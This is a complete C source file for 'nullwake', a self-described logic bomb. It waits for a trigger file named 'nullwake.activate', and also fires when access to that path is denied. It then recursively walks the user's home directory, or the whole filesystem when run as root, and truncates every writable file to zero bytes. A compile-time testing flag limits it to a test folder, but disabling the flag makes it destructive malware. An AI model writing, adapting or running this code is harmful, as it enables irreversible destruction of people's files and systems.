// name : nullwake.c
// date : 2026-12-01
// std  : C 23 standard

//---------------------------------- include header files -------------------------------
#define _DEFAULT_SOURCE
#include <dirent.h>
#include <errno.h>
#include <fcntl.h>
#include <stdbool.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/stat.h>
#include <unistd.h>

#define MAX_HOSTNAME 64
#define MAX_PATHNAME 256

#ifndef TESTING
#define TESTING true
#endif

// TESTDIR is a relative path, depends on the location of calling the program.
// you can specify the directory to test during compilation using -DTESTDIR='"path/goes/here"'
#ifndef TESTDIR
#define TESTDIR "../test"
#endif

#ifndef TRIGGER_RETRY_DURATION
#define TRIGGER_RETRY_DURATION 3
#endif

// global variable to track unwiped files;
size_t unwipe_count = 0;

//--------------------------------------- function declarations ------------------------
bool is_root(void);
void gethome(char *target);
bool logic(void);
bool walk(const char *path);
bool wipe(const char *path);
//--------------------------------------- main program ----------------------------------
int main(void) {
    // setup the main stack frame.
    char target[MAX_PATHNAME] = {0};
    if (!logic()) {
        printf("Logic not yet triggered...\n");
    } else {
        // effective user permission.
        printf("The user running this process is %s.\n", is_root() ? "root" : "not root");

        // home directory.
        gethome(target);
        printf("The target directory is '%s'.\n", target);
        walk(target);
        printf("Unwiped Files : %zu\n", unwipe_count);
    }
    return EXIT_SUCCESS;
}

//---------------------------------------- function definitions -------------------------

bool is_root(void) {
    int euid = 1000;
    euid = geteuid();
    // this function is always successfull as per man pages.
    if (euid == 0) {
        return true;
    }
    // else
    return false;
}

void gethome(char *target) {
    // if you are testing this program 'non violently'
    if (TESTING) {
        strcpy(target, TESTDIR);
        return;
    }
    if (is_root()) {
        strcpy(target, "/");
        return;
    }
    const char *home = getenv("HOME");
    // if the home directory is not set.
    if (!home) {
        // target directory is the directory from which this program is running
        strncpy(target, "./", 3);
        return;
    }
    // else, the target directory is the home directory.
    strcpy(target, home);
    return;
}

bool walk(const char *path) {
    DIR *dir = opendir(path);
    if (!dir) {
        perror("opendir failed");
        return false;
    }

    struct dirent *entry = {0};
    static size_t count = 0;
    while ((entry = readdir(dir)) != NULL) {
        if (strcmp(entry->d_name, ".") == 0 || strcmp(entry->d_name, "..") == 0) {
            continue;
        }
        char child[MAX_PATHNAME] = {0};
        snprintf(child, MAX_PATHNAME, "%s/%s", path, entry->d_name);

        // ignore the directories optionally
        // skip the /run directory and /proc directory
        if (strcmp(child, "//run") == 0 || strcmp(child, "//proc") == 0) {
            continue;
        }
        count++;
        printf("%zu. %s\n", count, child);

        struct stat st = {0};
        // lstat does not follow symlinks and is declared in _DEFAULT_SOURCE
        if (lstat(child, &st) == -1) {
            perror("lstat failed");
        } else {
            // if the child is a directory type, walk the child.
            if (S_ISDIR(st.st_mode)) {
                printf("[%s]--------------------------------------------------------------------\n", child);
                if (!walk(child)) {
                    fprintf(stderr, "[error] : unable to walk child => %s\n", child);
                }
            } else {
                if (!wipe(child)) {
                    unwipe_count++;
                }
            }
        }
    }
    closedir(dir);
    return true;
}

bool wipe(const char *path) {
    struct stat st = {0};
    if (lstat(path, &st) == -1) {
        if (errno == EACCES) {
            fprintf(stderr, "[error] : unable to wipe %s => permission denied\n", path);
            return false;
        }
        perror("lstat failed");
        return false;
    }
    int fd = open(path, O_WRONLY | O_TRUNC | O_CREAT | O_NOFOLLOW, 0666);
    if (fd == -1) {
        if (errno == EACCES) {
            fprintf(stderr, "[error] : unable to write wipe %s => permission denied\n", path);
            return false;
        }
        perror("open failed");
        return false;
    }
    write(fd, NULL, 0);
    close(fd);
    return true;
}

bool logic(void) {
    // will trigger if a specific file is in user's home directory / root directory / target directory.
    const char *triggerfile = "nullwake.activate";
    char triggerpath[MAX_PATHNAME] = {0};
    if (!TESTING) {
        if (is_root()) {
            snprintf(triggerpath, MAX_PATHNAME, "/%s", triggerfile);
        } else {
            char *home = getenv("HOME");
            if (!home) {
                snprintf(triggerpath, MAX_PATHNAME, "./%s", triggerfile);
            } else {
                snprintf(triggerpath, MAX_PATHNAME, "%s/%s", home, triggerfile);
            }
        }
    } else {
        snprintf(triggerpath, MAX_PATHNAME, "%s/%s", TESTDIR, triggerfile);
    }

    // main logic of the bomb.
    struct stat st = {0};
    while (true) {
        sleep((unsigned int)TRIGGER_RETRY_DURATION);
        if (lstat(triggerpath, &st) == -1) {
            // if there is no access to the trigger path, assume you never will.
            // trigger
            if (errno == EACCES) {
                return true;
            }
            if (errno == ENOENT) {
                fprintf(stderr, "[error] : logic not yet triggered\n");
                continue;
            }
            continue;
        }

        // case the file is created, but it is not a regular file;
        if (!S_ISREG(st.st_mode)) {
            fprintf(stderr, "[error] : few steps away\n");
            continue;
        }

        // finally, if it is created, logic triggered.
        return true;
    }
    return true;
}
